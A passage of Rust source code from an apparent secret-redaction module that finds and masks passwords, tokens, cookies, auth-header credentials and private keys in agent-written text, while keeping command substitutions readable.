const MAX_FLAG_GROUP: usize = 8;

/// Length of the option of [`user_password_at`] at the start of `t`, or 0.
fn user_flag_len(t: &str) -> usize {
    if let Some(flag) = USER_PASSWORD_FLAGS.iter().find(|f| t.starts_with(**f)) {
        return flag.len();
    }
    let Some(group) = t.strip_prefix('-') else {
        return 0;
    };
    let head = &group.as_bytes()[..group.len().min(MAX_FLAG_GROUP)];
    let n = run_len(head, |c| FLAGS_BEFORE_U.contains(&c));
    if group.as_bytes().get(n) == Some(&b'u') {
        n + 2
    } else {
        0
    }
}

/// `rsync -vu host:/path`: after a group of options, `:/` starts a path.
fn is_remote_path(flag: &str, password: &[u8]) -> bool {
    flag.len() > 2 && !flag.starts_with("--") && password.first() == Some(&b'/')
}

/// Auth schemes that may hold digits or dashes; under an
/// `…authorization` name any other one-word scheme of letters counts too.
const AUTH_SCHEMES: &[&str] = &["aws4-hmac-sha256", "scram-sha-1", "scram-sha-256", "dpop"];

/// Longest auth scheme word.
const MAX_SCHEME: usize = 32;

fn is_base64url(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
}

/// A JWT (`eyJ` header, payload, signature, dot-separated) at the start
/// of `b`: `Ok(length)`, or `Err(length of the header run)`. A failure
/// holds for every start inside that run: same payload and signature,
/// a shorter header.
fn jwt_at(b: &[u8]) -> Result<usize, usize> {
    let head = run_len(b, is_base64url);
    let fail = Err(head.max(1));
    let Some(rest) = b.get(head + 1..).filter(|_| b.get(head) == Some(&b'.')) else {
        return fail;
    };
    let payload = run_len(rest, is_base64url);
    let Some(sig) = rest
        .get(payload + 1..)
        .filter(|_| rest.get(payload) == Some(&b'.'))
    else {
        return fail;
    };
    let mut n = head + 2 + payload + run_len(sig, is_base64url);
    // An encrypted token (JWE) has two more parts.
    for _ in 0..2 {
        let more = b.get(n + 1..).filter(|_| b[n..].first() == Some(&b'.'));
        match more.map_or(0, |m| run_len(m, is_base64url)) {
            0 => break,
            part => n += 1 + part,
        }
    }
    if head >= 10 && payload >= 2 && n > 20 {
        Ok(n)
    } else {
        fail
    }
}

/// A value that ends an unquoted assignment value.
fn ends_value(c: u8) -> bool {
    c.is_ascii_whitespace() || b"\"'`;&|,<>)".contains(&c)
}

/// Where a quoted value ends, `body` starting after its quote and `close`
/// being the length up to its closing quote (or the end of the text): a
/// line break ends it too, and so does a command substitution, which a
/// shell runs and which is no secret. The agent writes the text: without
/// this, one quote never closed hid every line after it. A private key
/// keeps its own line breaks.
fn quoted_len(body: &str, close: usize) -> usize {
    let key = pem_at(body).map_or(0, |(n, _)| n).min(close);
    let b = &body.as_bytes()[key..close];
    let end = b
        .iter()
        .enumerate()
        .position(|(k, &c)| ends_line(c) || c == b'`' || starts_substitution(&b[k..]));
    let len = key + end.unwrap_or(b.len());
    charge(len);
    len
}

/// `$(`: the text after it is a command.
fn starts_substitution(b: &[u8]) -> bool {
    b.starts_with(b"$(")
}

/// Spaces or tabs at the start of `b`.
fn blanks(b: &[u8]) -> usize {
    run_len(b, |c| c == b' ' || c == b'\t')
}

/// Length of the value starting `rest`: a quoted value to its closing
/// quote (see [`quoted_len`]), else up to a byte of [`ends_value`] or a
/// command substitution. 0 when it holds no secret.
pub(crate) fn value_len(rest: &str) -> usize {
    match rest.as_bytes().first() {
        Some(&q @ (b'\'' | b'"')) => {
            let body = &rest[1..];
            let close = find_char(body, |c| c == char::from(q));
            match quoted_len(body, close.unwrap_or(body.len())) {
                0 if close != Some(0) => 0,
                n if close == Some(n) => n + 2,
                n => n + 1,
            }
        }
        // A private key goes whole, not its first word.
        _ if let Some((key, _)) = pem_at(rest) => key,
        _ => {
            // Up to the first of the two: a whole word read for a `$(` at
            // its start would be read again from there.
            let b = rest.as_bytes();
            let len = (0..b.len())
                .find(|&k| ends_value(b[k]) || starts_substitution(&b[k..]))
                .unwrap_or(b.len());
            charge(len);
            len
        }
    }
}

/// Longest part of a name with no value that is read again, counted from its
/// first byte that no unquoted value holds.
const MAX_ODD_NAME: usize = 64;

/// Bytes of a cookie's name (`name`) or value at the start of `b`. Unlike
/// [`ends_value`], a cookie holds `,`, `&` or `|`; never a blank, a quote or
/// a command.
fn cookie_run(b: &[u8], name: bool) -> usize {
    let len = (0..b.len())
        .find(|&k| {
            let t = &b[k..];
            t[0].is_ascii_whitespace()
                || b"\"'`;".contains(&t[0])
                || name && t[0] == b'='
                || [&b"$("[..], b"&&", b"||", b"\\\""]
                    .iter()
                    .any(|s| t.starts_with(s))
        })
        .unwrap_or(b.len());
    charge(len);
    len
}

/// Length of the cookies a header lists (`a=1; sid=2`, with the attributes
/// of a `Set-Cookie`): each is a session. 0 when `rest` starts with none.
fn cookies_len(rest: &str) -> usize {
    const FLAGS: [&str; 3] = ["httponly", "secure", "partitioned"];
    let b = rest.as_bytes();
    let (mut end, mut at) = (0, 0);
    loop {
        let name = cookie_run(&b[at..], true);
        if name > 0 && b.get(at + name) == Some(&b'=') {
            let start = at + name + 1;
            end = start + cookie_run(&b[start..], false);
            // `sid="…"`: the quotes are the value's, not the header's.
            if end == start && b.get(start) == Some(&b'"') {
                let inside = cookie_run(&b[start + 1..], false);
                if inside > 0 && b.get(start + 1 + inside) == Some(&b'"') {
                    end = start + inside + 2;
                }
            }
        } else if end > 0
            && FLAGS
                .iter()
                .any(|f| b[at..at + name].eq_ignore_ascii_case(f.as_bytes()))
        {
            end = at + name;
        } else {
            // No cookie: the mask ends at the first byte of `ends_value` and
            // what follows is read again. A long name is hidden whole
            // instead: `cookie:<` repeated was read to its end from each of
            // its repeats.
            let odd = b[at..at + name].iter().position(|&c| ends_value(c));
            if odd.is_some_and(|k| name - k > MAX_ODD_NAME) {
                return at + name;
            }
            return end;
        }
        let gap = blanks(&b[end..]);
        if b.get(end + gap) != Some(&b';') {
            return end;
        }
        at = end + gap + 1;
        at += blanks(&b[at..]);
    }
}

/// Length of the credential after an auth scheme: one word or quoted
/// value (`Bearer abc`), or a list of parameters
/// (`Digest username="a", response="b"`). What follows is not the
/// credential: it stays readable.
fn credential_len(rest: &str) -> usize {
    let b = rest.as_bytes();
    let mut end = 0;
    loop {
        let name = run_len(&b[end..], is_name_byte);
        if name == 0 || b.get(end + name) != Some(&b'=') {
            break;
        }
        let value = value_len(&rest[end + name + 1..]);
        let next = end + name + 1 + value;
        if value == 0 {
            break;
        }
        end = next;
        let gap = blanks(&b[end..]);
        if b.get(end + gap) != Some(&b',') {
            return end;
        }
        let after = end + gap + 1;
        let start = after + blanks(&b[after..]);
        // Another parameter follows, or the list ends at its last value.
        let more = run_len(&b[start..], is_name_byte);
        if more == 0 || b.get(start + more) != Some(&b'=') {
            return end;
        }
        end = start;
    }
    end + value_len(&rest[end..])
}

/// A line break.
fn ends_line(c: u8) -> bool {
    c == b'\r' || c == b'\n'
}

/// Where the credential starts in a value that opens with an auth scheme
/// (`Token <credential>`): `Bearer` or `Basic` under any sensitive name;
/// under an `…authorization` name, any one-word scheme of letters, or one
/// of [`AUTH_SCHEMES`]. `None` when the value has no such scheme.
fn scheme_len(name: &str, v: &[u8]) -> Option<usize> {
    let word = run_len(v, |c| c.is_ascii_alphanumeric() || c == b'-');
    let gap = blanks(&v[word..]);
    let credential = v.get(word + gap).is_some_and(|&c| !ends_line(c));
    if word == 0 || word > MAX_SCHEME || gap == 0 || !credential {
        return None;
    }
    let w = &v[..word];
    let is = |s: &str| w.eq_ignore_ascii_case(s.as_bytes());
    let auth = normalize_key(name).ends_with("authorization");
    let scheme = is("bearer")
        || is("basic")
        || auth && (w.iter().all(u8::is_ascii_alphabetic) || AUTH_SCHEMES.iter().any(|s| is(s)));
    scheme.then_some(word + gap)
}

/// `NAME=value`, `NAME = value`, `name: value` (YAML), `name:value` or
/// `--name value` (a long option) with a sensitive name: `Ok((length,
/// name and separator kept))`, or `Err(length of the name run)` when it
/// fails, a failure that holds for every start inside that name. After an
/// auth scheme (`Authorization: Token …`) the scheme stays and the
/// credential goes ([`credential_len`]). `configured`: `configure set` stands
/// before the name (`aws configure set aws_secret_access_key …`).
fn assignment_at(t: &str, configured: bool) -> Result<(usize, usize), usize> {
    let b = t.as_bytes();
    let name = run_len(b, is_name_byte);
    let fail = Err(name.max(1));
    if name < 3 {
        return fail;
    }
    let before = blanks(&b[name..]);
    let mut j = name + before;
    let value_at = match b.get(j) {
        // `name => 'value'` (Ruby, PHP, Oracle), told from a shell's
        // redirection by the blank or the quote that follows.
        Some(b'=')
            if b.get(j + 1) == Some(&b'>')
                && b.get(j + 2).is_some_and(|c| b" \t'\"".contains(c)) =>
        {
            j += 2;
            j + blanks(&b[j..])
        }
        // `NAME=value`, or `NAME = value` with spaces on both sides.
        Some(b'=') => {
            j += 1;
            if before > 0 { j + blanks(&b[j..]) } else { j }
        }
        // `name: value`, or `name:value`; never `name::path` (code) nor
        // `name://` (a URL).
        // `name := value` (Go, PL/SQL).
        Some(b':') if b.get(j + 1) == Some(&b'=') => {
            j += 2;
            j + blanks(&b[j..])
        }
        Some(b':') => {
            j += 1;
            let block = yaml_block(&b[j..]);
            if block > 0 {
                j += block;
            }
            let after = blanks(&b[j..]);
            if after == 0 && (b.get(j) == Some(&b':') || b[j..].starts_with(b"//")) {
                return fail;
            }
            j + after
        }
        // `--password value`: a long option, then a value that is not
        // another option.
        Some(&c)
            if before > 0 && b.starts_with(b"--") && c != b'-' && !takes_no_value(&t[2..name]) =>
        {
            j
        }
        // `aws configure set NAME value`.
        Some(_) if before > 0 && configured => j,
        // `PASSWORD 'value'` (SQL): a quoted value right after the name.
        Some(b'\'') if before > 0 => j,
        _ => return fail,
    };
    if !key_is_sensitive(&t[..name]) {
        return fail;
    }
    // `password = b"…"`, `PASSWORD = N'…'` (SQL), `PASSWORD=$'…'` (a shell):
    // the quoted text is the value. With no blank, a letter may be the value
    // itself (`"PASSWORD=b"`).
    let glued = !b[value_at - 1].is_ascii_whitespace();
    let prefix = literal_prefix(&b[value_at..]);
    let shell = b[value_at..].starts_with(b"$'") || b[value_at..].starts_with(b"N'");
    let value_at = value_at + if glued && !shell { 0 } else { prefix };
    let rest = &t[value_at..];
    // `auth=("bob", "…")`, `auth=HTTPBasicAuth("bob", "…")` (Python),
    // `password: str = "…"`.
    if let Some((end, at)) = called_value_at(rest).or_else(|| typed_value_at(rest)) {
        return Ok((value_at + end, value_at + at));
    }
    // A private key goes whole, whatever the name.
    if let Some((len, _)) = pem_at(rest) {
        return Ok((value_at + len, value_at));
    }
    if let Some(at) = scheme_len(&t[..name], rest.as_bytes()) {
        let credential = credential_len(&rest[at..]);
        if credential == 0 {
            return fail;
        }
        return Ok((value_at + at + credential, value_at + at));
    }
    let cookies = match normalize_key(&t[..name]) {
        k if k.ends_with("cookie") || k.ends_with("cookies") => cookies_len(rest),
        _ => 0,
    };
    let value = if cookies > 0 {
        cookies
    } else {
        value_len(rest)
    };
    // A count under a `…tokens` name (`max_tokens=4096`) is no secret.
    let count = value > 0
        && rest.as_bytes()[..value].iter().all(u8::is_ascii_digit)
        && is_count_name(&t[..name]);
    if value == 0 || count {
        return fail;
    }
    Ok((value_at + value, value_at))
}

/// Length of the header of a YAML block (` |`, ` >-`, up to the indented
/// line that follows), or 0. The secret is the first word of that line: a
/// mask that took the lines after it could hide commands.
pub(crate) fn yaml_block(b: &[u8]) -> usize {
    let mut j = blanks(b);
    if !matches!(b.get(j), Some(b'|' | b'>')) {
        return 0;
    }
    j += 1;
    j += run_len(&b[j..], |c| c.is_ascii_digit() || b"+-".contains(&c));
    j += blanks(&b[j..]);
    if b.get(j) == Some(&b'\r') {
        j += 1;
    }
    if b.get(j) == Some(&b'\n') && blanks(&b[j + 1..]) > 0 {
        j + 1
    } else {
        0
    }
}

/// `IDENTIFIED BY 'value'` (SQL), quoted or not, with or without its
/// `PASSWORD` or `VALUES` word, or `IDENTIFIED WITH plugin BY 'value'` (or
/// `AS 'hash'`, MySQL 8): `(length, bytes kept)`.
fn identified_by_at(t: &str) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let word = |at: usize, w: &str| {
        let end = at + w.len();
        let found = b
            .get(at..end)
            .is_some_and(|x| x.eq_ignore_ascii_case(w.as_bytes()));
        let gap = b.get(end..).map_or(0, blanks);
        (found && gap > 0).then_some(end + gap)
    };
    let mut from = word(0, "identified")?;
    let with = word(from, "with");
    if let Some(at) = with {
        let head = &b[at..b.len().min(at + MAX_TEXT_KEY)];
        let plugin = run_len(head, |c| is_name_byte(c) || b"\"'`".contains(&c));
        from = at + plugin + blanks(&b[at + plugin..]);
    }
    let by = word(from, "by").or_else(|| with.and_then(|_| word(from, "as")))?;
    let at = word(by, "password")
        .or_else(|| word(by, "values"))
        .unwrap_or(by);
    match value_len(&t[at..]) {
        0 => None,
        n => Some((at + n, at)),
    }
}

/// How the strings of a pair read inside a text are quoted.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Quote {
    /// JSON: `"key"`.
    Double,
    /// JSON quoted in a JSON string: `\"key\"`.
    Escaped,
    /// A Python or JavaScript literal: `'key'`.
    Single,
}

impl Quote {
    fn mark(self) -> &'static [u8] {
        match self {
            Quote::Double => b"\"",
            Quote::Escaped => b"\\\"",
            Quote::Single => b"'",
        }
    }
}

/// End of the string whose content starts `b` (the index of its closing
/// quote, or `b.len()`).
fn json_string_end(b: &[u8], q: Quote) -> usize {
    let mut j = 0;
    while j < b.len() {
        match b[j] {
            b'\\' if q == Quote::Escaped && b.get(j + 1) == Some(&b'"') => break,
            b'\\' => j += 2,
            b'"' if q == Quote::Double => break,
            b'\'' if q == Quote::Single => break,
            _ => j += 1,
        }
    }
    charge(j);
    j.min(b.len())
}

/// End (exclusive) of the object or array opening `b`, or `b.len()`. A
/// block is data: a call or a command in it, outside its strings, ends it
/// and stays readable.
fn json_block_end(b: &[u8], q: Quote) -> usize {
    json_block(b, q).0
}

/// [`json_block_end`], and how many of its blocks are still open there.
fn json_block(b: &[u8], q: Quote) -> (usize, usize) {
    let mut depth = 0usize;
    let mut j = 0;
    while j < b.len() {
        match b[j] {
            b'{' | b'[' => depth += 1,
            b'}' | b']' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    charge(j);
                    return (j + 1, 0);
                }
            }
            b'"' if q != Quote::Escaped => {
                j += 1 + json_string_end(&b[j + 1..], Quote::Double);
            }
            b'\'' if q == Quote::Single => {
                j += 1 + json_string_end(&b[j + 1..], Quote::Single);
            }
            b'(' | b'`' | b'$' | b';' | b'|' | b'&' => {
                charge(j);
                return (j, depth);
            }
            _ => {}
        }
        j += 1;
    }
    charge(b.len());
    (b.len(), depth)
}

/// A `"key": value` pair of JSON quoted inside a text (`Response:
/// {"access_token":"…"}`), with escaped quotes (`{\"password\":…}`), or
/// single-quoted (Python `{'password': '…'}`), whose key is sensitive:
/// `(length, bytes kept)`. A string value keeps its quotes; any other
/// value (a number, an object) goes whole. An option in a quoted list of
/// arguments (`['mysql', '--password', '…']`) hides the item after it
/// ([`flag_hides`]).
fn json_pair_at(t: &str) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let quote = match b[0] {
        b'\\' => Quote::Escaped,
        b'\'' => Quote::Single,
        _ => Quote::Double,
    };
    let q = quote.mark();
    let k0 = q.len();
    let key_len = b[k0..]
        .iter()
        .take(MAX_TEXT_KEY + 1)
        .take_while(|&&c| is_name_byte(c) || c == b' ')
        .count();
    charge(key_len);
    if key_len == 0 || key_len > MAX_TEXT_KEY || !b[k0 + key_len..].starts_with(q) {
        return None;
    }
    let key = &t[k0..k0 + key_len];
    let mut j = k0 + key_len + q.len();
    j += run_len(&b[j..], |c| c.is_ascii_whitespace());
    if b.get(j) == Some(&b',') && key.starts_with('-') {
        return quoted_argument_at(t, key, j + 1, quote);
    }
    if !key_is_sensitive(key) {
        return None;
    }
    if b.get(j) != Some(&b':') {
        return code_value_at(t, j);
    }
    j += 1;
    j += run_len(&b[j..], |c| c.is_ascii_whitespace());
    let v = &b[j..];
    if let Some(vq) = value_quote(v, quote) {
        let start = j + vq.mark().len();
        let end = start + quoted_len(&t[start..], json_string_end(&b[start..], vq));
        return (end > start).then_some((end, start));
    }
    let len = match v.first()? {
        b'{' | b'[' => json_block_end(v, quote),
        _ if let Some((key, _)) = pem_at(&t[j..]) => key,
        _ => run_len(v, |c| {
            !(c.is_ascii_whitespace() || b",}]\"'\\".contains(&c))
        }),
    };
    let count = v[..len].iter().all(u8::is_ascii_digit) && is_count_name(key);
    (len > 0 && !count).then_some((j + len, j))
}

/// After a sensitive name in quotes, at `t[j..]`: `=> 'value'` (PHP, Ruby,
/// Perl) or `] = 'value'` (`config["password"] = …`). Only a quoted value: any
/// other is code, which the approver reads.
fn code_value_at(t: &str, mut j: usize) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    if b[j..].starts_with(b"=>") {
        j += 2;
    } else {
        if b.get(j) != Some(&b']') {
            return None;
        }
        j += 1;
        j += blanks(&b[j..]);
        if b.get(j) != Some(&b'=') {
            return None;
        }
        j += 1;
    }
    j += run_len(&b[j..], |c| c.is_ascii_whitespace());
    quoted_literal_at(t, j)
}

/// The text between the quotes that open `t[j..]`: `(its end, its start)`.
fn quoted_literal_at(t: &str, mut j: usize) -> Option<(usize, usize)> {
    j += literal_prefix(&t.as_bytes()[j..]);
    let v = &t.as_bytes()[j..];
    let quote = [Quote::Double, Quote::Escaped, Quote::Single]
        .into_iter()
        .find(|q| v.starts_with(q.mark()))?;
    let start = j + quote.mark().len();
    let end = start + quoted_len(&t[start..], json_string_end(&t.as_bytes()[start..], quote));
    (end > start).then_some((end, start))
}

/// The second item of `"first", "second"`, `t[j..]` starting at the first
/// one, when `first` is accepted: `(its end, its start)`.
fn second_literal_at(t: &str, j: usize, accept: impl Fn(&str) -> bool) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let gap = |j: usize| j + run_len(&b[j..], |c| c.is_ascii_whitespace());
    let quote = [Quote::Double, Quote::Escaped, Quote::Single]
        .into_iter()
        .find(|q| b[j..].starts_with(q.mark()))?;
    let at = j + quote.mark().len();
    let head = &b[at..b.len().min(at + MAX_TEXT_KEY)];
    let first = run_len(head, |c| !ends_line(c) && !b"\"'\\".contains(&c));
    let end = at + first;
    if !b[end..].starts_with(quote.mark()) || !accept(t.get(at..end)?) {
        return None;
    }
    let comma = gap(end + quote.mark().len());
    if b.get(comma) != Some(&b',') {
        return None;
    }
    quoted_literal_at(t, gap(comma + 1))
}

/// Most blanks between the parenthesis of a call and its first argument.
const MAX_CALL_GAP: usize = 8;

/// A call that names a secret, then gives it: `define('DB_PASSWORD', '…')`,
/// `getenv("DB_PASSWORD", "…")`, `setRequestHeader("X-Api-Key", "…")`, or
/// `HTTPBasicAuth('bob', '…')`. `i` is the quote of its first argument.
fn call_secret_at(s: &str, i: usize) -> Option<(usize, usize)> {
    let before = &s.as_bytes()[..i];
    let gap = before.iter().rev().take(MAX_CALL_GAP);
    let gap = gap.take_while(|c| c.is_ascii_whitespace()).count();
    let call = before[..i - gap].strip_suffix(b"(")?;
    let login = call.ends_with(b"HTTPBasicAuth");
    second_literal_at(&s[i..], 0, |first| login || key_is_sensitive(first))
}

/// `t` is a call whose first argument is quoted and that hides its second
/// one: up to that second one, `(its end, its start)`.
fn called_value_at(t: &str) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let name = run_len(&b[..b.len().min(MAX_TEXT_KEY)], |c| {
        is_name_byte(c) || c == b':'
    });
    if b.get(name) != Some(&b'(') {
        return None;
    }
    let first = name + 1 + run_len(&b[name + 1..], |c| c.is_ascii_whitespace());
    if name == 0 {
        return second_literal_at(t, first, |_| true);
    }
    let first = first.min(name + 1 + MAX_CALL_GAP);
    call_secret_at(t, first).map(|(end, at)| (first + end, first + at))
}

/// Length of what may stand before the quote of a literal (`b"…"`, `N'…'`,
/// `$'…'`, `@"…"`), or 0.
fn literal_prefix(b: &[u8]) -> usize {
    let head = &b[..b.len().min(3)];
    let n = run_len(head, |c| b"bBrRuUfFN@$".contains(&c));
    match b.get(n) {
        Some(b'"' | b'\'') if n < 3 => n,
        _ => 0,
    }
}

/// Types written between a name and its value (`password: str = "…"`).
const TEXT_TYPES: [&str; 5] = ["&'static str", "&str", "string", "String", "str"];

/// The value after such a type, `t` starting at it.
fn typed_value_at(t: &str) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let kind = TEXT_TYPES.iter().find(|k| t.starts_with(**k))?;
    let mut at = kind.len();
    at += blanks(&b[at..]);
    if b.get(at) != Some(&b'=') {
        return None;
    }
    at += 1;
    quoted_literal_at(t, at + blanks(&b[at..]))
}

/// The quote opening `v`. A Python literal may quote its value either way.
fn value_quote(v: &[u8], quote: Quote) -> Option<Quote> {
    if v.starts_with(quote.mark()) {
        Some(quote)
    } else {
        (quote == Quote::Single && v.first() == Some(&b'"')).then_some(Quote::Double)
    }
}

/// The item of a quoted list after the option `flag`, from `from`, just
/// after the comma: `(length, bytes kept)` when the option hides it.
fn quoted_argument_at(t: &str, flag: &str, from: usize, quote: Quote) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let j = from + run_len(&b[from..], |c| c.is_ascii_whitespace());
    let Some(vq) = value_quote(&b[j..], quote) else {
        let digits = run_len(&b[j..], |c| c.is_ascii_digit());
        return (digits > 0 && flag_hides(flag, None, true)).then_some((j + digits, j));
    };
    let start = j + vq.mark().len();
    let closed = start + json_string_end(&b[start..], vq);
    let after = (closed + vq.mark().len()).min(b.len());
    // In an object, the text after a value is the next key.
    let next = after + run_len(&b[after..], |c| c.is_ascii_whitespace());
    if b.get(next) == Some(&b':') {
        return None;
    }
    let end = start + quoted_len(&t[start..], closed - start);
    (end > start && flag_hides(flag, Some(&t[start..end]), false)).then_some((end, start))
}

/// `<password>…</password>` (XML, HTML forms) with a sensitive element
/// name: the text up to the next `<` (or the end) goes.
fn xml_element_at(t: &str) -> Option<(usize, usize)> {
    let b = t.as_bytes();
    let name = b[1..]
        .iter()
        .take(MAX_TEXT_KEY + 1)
        .take_while(|&&c| is_name_byte(c))
        .count();
    charge(name);
    if name == 0 || name > MAX_TEXT_KEY || b.get(1 + name) != Some(&b'>') {
        return None;
    }
    if !key_is_sensitive(&t[1..=name]) {
        return None;
    }
    let start = name + 2;
    let text = &t[start..];
    // Up to its closing tag; without one, `<password>` may be a shell
    // redirection, and only one word goes.
    let len = match find_char(text, |c| c == '<') {
        Some(n) if b[start + n..].starts_with(b"</") => n,
        _ => value_len(text),
    };
    (len > 0).then_some((start + len, start))
}

/// `-u user:password`, `-uuser:password`, `--user user:password` or
/// `--user=user:password` (curl, wget), quoted or not: the password goes,
/// its quotes stay. `opener`: the quote just before the option, which the
/// same quote right after it closes (`'-u', …`). `Err(bytes read)` when it fails, a failure that holds for every start inside them.
fn user_password_at(t: &str, opener: Option<u8>) -> Result<(usize, usize), usize> {
    let b = t.as_bytes();
    let mut j = user_flag_len(t);
    if j == 0 {
        return Err(1);
    }
    let flag = &t[..j];
    let gap = blanks(&b[j..]);
    if flag.starts_with("--") {
        // A long option ends at `=` or a blank (`--username` is not one).
        match b.get(j) {
            Some(b'=') => j += 1,
            Some(_) if gap > 0 => j += gap,
            _ => return Err(j),
        }
    } else {
        j += gap;
    }
    if gap == 0 && opener.is_some() && b.get(j).copied() == opener {
        return Err(j);
    }
    if let Some(&mark @ (b'\'' | b'"')) = b.get(j) {
        return quoted_user_password_at(b, j + 1, mark)
            .and_then(|(end, at)| found(b, flag, end, at));
    }
    let user = run_len(&b[j..], |c| !ends_value(c) && c != b':');
    j += user;
    if user == 0 || b.get(j) != Some(&b':') {
        return Err(j.max(1));
    }
    j += 1;
    // `bob:'…'`: only the password is quoted.
    if let Some(&mark @ (b'\'' | b'"')) = b.get(j) {
        j += 1;
        let password = quoted_run(&b[j..], |c| c == mark);
        // `a:"password":…`: a name, and its value comes after it.
        return if password == 0 || b[j + password..].starts_with(&[mark, b':']) {
            Err(j)
        } else {
            found(b, flag, j + password, j)
        };
    }
    let password = run_len(&b[j..], |c| !ends_value(c));
    if password == 0 {
        return Err(j);
    }
    found(b, flag, j + password, j)
}

/// `b[at..end]` is the password of `flag`, unless a path starts there.
fn found(b: &[u8], flag: &str, end: usize, at: usize) -> Result<(usize, usize), usize> {
    if is_remote_path(flag, &b[at..end]) {
        Err(at)
    } else {
        Ok((end, at))
    }
}

/// [`user_password_at`] for `'user:password'`, `b[start..]` being the text
/// after its quote. The user may hold a blank or the other quote. A user
/// that starts with `+` is a date format (`date -u '+%H:%M'`).
fn quoted_user_password_at(b: &[u8], start: usize, mark: u8) -> Result<(usize, usize), usize> {
    let user = quoted_run(&b[start..], |c| c == mark || c == b':');
    let colon = start + user;
    if user > 0 && b.get(colon) == Some(&b':') && b[start] != b'+' {
        let password = quoted_run(&b[colon + 1..], |c| c == mark);
        if password > 0 {
            return Ok((colon + 1 + password, colon + 1));
        }
    }
    // It says nothing of an option after its quote. Two of these readings
    // share no byte unless their quotes differ: the work stays linear.
    Err(start)
}

/// Length of a quoted text that `ends` closes, with the other bounds of
/// [`quoted_len`]: a line break, a backquote, a command substitution.
fn quoted_run(b: &[u8], ends: impl Fn(u8) -> bool) -> usize {
    let len = (0..b.len())
        .find(|&k| ends(b[k]) || ends_line(b[k]) || b[k] == b'`' || starts_substitution(&b[k..]))
        .unwrap_or(b.len());
    charge(len);
    len
}

/// `-----BEGIN` in base64, up to the last letter its next byte leaves alone.
const BASE64_PEM_START: &str = "LS0tLS1CRUdJTi";

/// The start of the first and of the last line of a private key.
const KEY_BEGIN: &str = "-----BEGIN ";
const KEY_END: &str = "-----END ";
/// How a key starts: in PEM, then in a PuTTY file ([`putty_at`]).
const PRIVATE_KEYS: [&str; 3] = [KEY_BEGIN, "PuTTY-User-Key-File-", "Private-Lines: "];

/// Most blanks before a line of a key that has no `-----END`.
const MAX_KEY_INDENT: usize = 64;

/// Most digits of a line number before a line of a key.
const MAX_LINE_NUMBER: usize = 8;

/// Length of the name when `b` starts with `Name: `, else 0.
fn header_name(b: &[u8]) -> usize {
    let name = run_len(b, |c| c.is_ascii_alphanumeric() || c == b'-');
    if b[name..].starts_with(b": ") {
        name
    } else {
        0
    }
}

/// `b` starts with a word long enough to be a line of a key.
fn starts_key_line(b: &[u8]) -> bool {
    let first = &b[..b.len().min(MIN_KEY_WORD)];
    run_len(first, is_base64) == MIN_KEY_WORD
}

fn is_base64(c: u8) -> bool {
    c.is_ascii_alphanumeric() || b"+/=".contains(&c)
}

/// Shortest word of a key's body that needs no `-----END` after it: a
/// shorter one in the middle may be a command.
const MIN_KEY_WORD: usize = 24;

/// Length of the line break at the start of `b`: a real one, or one
/// written out (`\\n`, `\\r\\n`).
fn break_len(b: &[u8]) -> usize {
    match b {
        [b'\n' | b'\r' | b' ' | b'\t', ..] => 1,
        [b'\\', b'n' | b'r' | b't', ..] => 2,
        _ => 0,
    }
}

/// Every line break and blank at the start of `b`.
fn breaks_len(b: &[u8]) -> usize {
    let mut n = 0;
    while break_len(&b[n..]) > 0 {
        n += break_len(&b[n..]);
    }
    charge(n);
    n
}

/// Longest part of a header line read without a word of a key: past it the
/// line is taken for an odd one. Each of its long words starts a reading: with
/// no limit, each would read the whole line.
const MAX_KEY_HEADER: usize = 1024;

/// Length of a private key's body, `t` starting right after its first
/// line: base64 words and `Name: value` lines, up to `end` (kept out). A
/// line that belongs to no key ends it, so that nothing hides behind a
/// key that never ends: only the last word may be short. A header line with
/// an odd character (`Comment: Alice <alice@…>`) is such a line, and stays
/// readable; the key after it is still masked ([`key_line_at`]).
fn key_body_len(t: &str, end: &str) -> usize {
    let b = t.as_bytes();
    let (mut n, mut kept) = (0, 0);
    loop {
        n += breaks_len(&b[n..]);
        if t[n..].starts_with(end) {
            return n;
        }
        let word = run_len(&b[n..], |c| {
            c.is_ascii_alphanumeric() || b"+/=".contains(&c)
        });
        let name = header_name(&b[n..]);
        if name > 0 {
            // The rule of a sensitive name reads its value better.
            let named = key_is_sensitive(&t[n..n + name]);
            // `DEK-Info: AES-128-CBC,…`, `Comment: rsa-key-20200101`. The
            // key may be written on the same line: when an odd character ends
            // that line, what was read is masked up to its last word of a key
            // or its last start of one, which reads the rest: no byte is read
            // again from each of them.
            let mut at = n + name;
            while b
                .get(at)
                .is_some_and(|c| c.is_ascii_alphanumeric() || b" :,./()_@+=-".contains(c))
            {
                charge(0);
                if b[at] == b'-' && t[at..].starts_with(end) {
                    return at;
                }
                if b[at] == b'-' && t[at..].starts_with(KEY_BEGIN) {
                    kept = at;
                }
                if at.saturating_sub(kept.max(n)) > MAX_KEY_HEADER {
                    return kept;
                }
                if b[at - 1] == b' ' && !named {
                    // `password=…` is no line of a key: its own rule reads it.
                    let word = run_len(&b[at..], |c| {
                        c.is_ascii_alphanumeric() || b"+/".contains(&c)
                    });
                    if word >= MIN_KEY_WORD {
                        kept = at + word;
                    }
                }
                at += 1;
            }
            n = at;
            if n < b.len() && break_len(&b[n..]) == 0 {
                return kept;
            }
            kept = n;
        } else if word >= MIN_KEY_WORD {
            n += word;
            kept = n;
        } else {
            // The last line of a key: `end`, or the end of the text, is
            // all that may follow (a PGP checksum, `=AbCd`, before it).
            let mut last = n;
            for _ in 0..2 {
                last += run_len(&b[last..], |c| {
                    c.is_ascii_alphanumeric() || b"+/=".contains(&c)
                });
                let after = last + breaks_len(&b[last..]);
                if after == b.len() || t[after..].starts_with(end) {
                    return after;
                }
                last = after;
            }
            return kept;
        }
    }
}

/// `before` ends with a line break, then at most [`MAX_KEY_INDENT`] blanks.
fn starts_line_after_blanks(before: &[u8]) -> bool {
    let blanks = before
        .iter()
        .rev()
        .take(MAX_KEY_INDENT)
        .take_while(|&&c| c == b' ' || c == b'\t')
        .count();
    charge(blanks);
    let line = &before[..before.len() - blanks];
